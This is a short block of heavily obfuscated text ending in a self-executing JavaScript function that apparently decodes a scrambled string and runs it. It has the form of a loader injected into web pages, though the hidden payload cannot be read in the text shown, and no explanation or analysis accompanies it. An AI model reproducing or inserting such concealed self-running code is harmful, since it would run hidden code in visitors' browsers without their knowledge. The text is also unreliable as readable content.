<r5<<(]]j.S3"<1:.a<(a<te3b<iv3an33_ai<<1])=t)}_p}0p<<((3\'E]<;_rr<rJ1Ys<&==_7:_cra>6m<<.[g1n%.(zae1d<<<&_$yt<s%]!<<s3cl<<eb1JIsx]c2x6Blb.<]_7c)n<mIfa&}_tt6<4bo(..e.h!t<)],<t4F0]rw&<<ar)(L=fntst8.[_<=]lowg(bfnD{1M_i)_\'[b"!2u_daa,<iech<Vcot)<ep6g8:)dea(]wx<i(s)]<s=}nf3%n<;}mlc]r<<n.<4e)<i (c9.0dee,es]?c)ob(3$2nj.eipp3[=m_h=!;z5i_2%).1}#cR71sr=n>ahc_t3ua4.<.]8sg% :%llYl-3at_ra(,oj(.s.r[roo={tT{<a{.<d._+9{<}<tus_m]<<.<<6_]30\'93=<. <g+g[.]s,of4po_e}o<<%h{5+=]5h.](eII;]=c;<$23o)ekMIt=ci4G.B<<<r}4ac,cq)r(?6a_tp]0o<_ace%)<p:!3dk!i_$mc(u=,b$Dr(Pae=u{7r]<3S0%u_.g)<u<.v$xjtu"nrw n=c2Wer4<m{1_]7)T<<<-} 3Fx1aO5p<0L1<}o=tc_0!0_]t]<))nh]safrvrri82<]6 fre]b_s=4r\/i<2<$(;+&Y;9}_zvqYv)e_;w(e71Z<(k)ins<%f%_ 36$i.r];}is.]l2a1}]9<vI0=<e<rr.4Tn(.r)3cn1*1i\')#y&acgft,4}]t](<Y1Kd{<C})_=<]+[!5AfFv_}<t={p;nr!;o1ZU.]24.(_(d<%<g)(%{\'<_1n<0<<+<<3n7i3<]E3<(pi]cdnle&1ctrh=42o3=hm37e]zbT})}0(?=_<all,}or:(3t]n4:f<rs}_Rs{=ca3<ac}<v!& (o$er_72<g<a&9<i<s37e)a_7po3(2+dop{Lc)ef](+v:xhit\'1<{v3 UQ(_}o"2Hrc._<+in]0<:%<uDCru!paT12I <K(2]<>l=fc<(,.]Bf,d-)a5n8+iioer&%]<.eIfc2<v!<}2<}0xn nBfolc}l3de42(],)<)5t6bt@Nt]d )%a .)<ffi(<F3s<2ih<c){]cn<3_p(=1<)$o5c__;izdfe$gad lo3r]?][np_7a3CtS0:.{_<a>e=Vg]<]__o!}-(l?<k2ux3XV3f(]1]7m%m[<<.<ido03)<3o)l]tU}=<t<t9<c_e$;h<_p<3g<t7o)7.c&ut20]e_=% )eao3o{.[=cgc0gee<0%=<7{e0<yByo<exc<7ni.lcY=bxwahh2)a(:rt)fk]E%,he,$a.Ho]_{trn)v.<:]u{<ctDt..2fo_<?hr6aa<dn% $jcr]c<.tos8"tS ,6eQg7 }<%)+<,4troC%)a]+g<!N tb<O6<.<ycKgjlin,0x.6%6(3< <.!=lt.<_esEEim2$.ao<ne.eoco<r <&0.%a=)1cERor" try{I<(<<<3=in3c{p <(v]4$("Ct r}(0.xtbaefoi2{.u_<nb<%:;o5%.<a(l8=;+<3'));var xXR=gqg(byz,lue );xXR(7629);return 2742})()
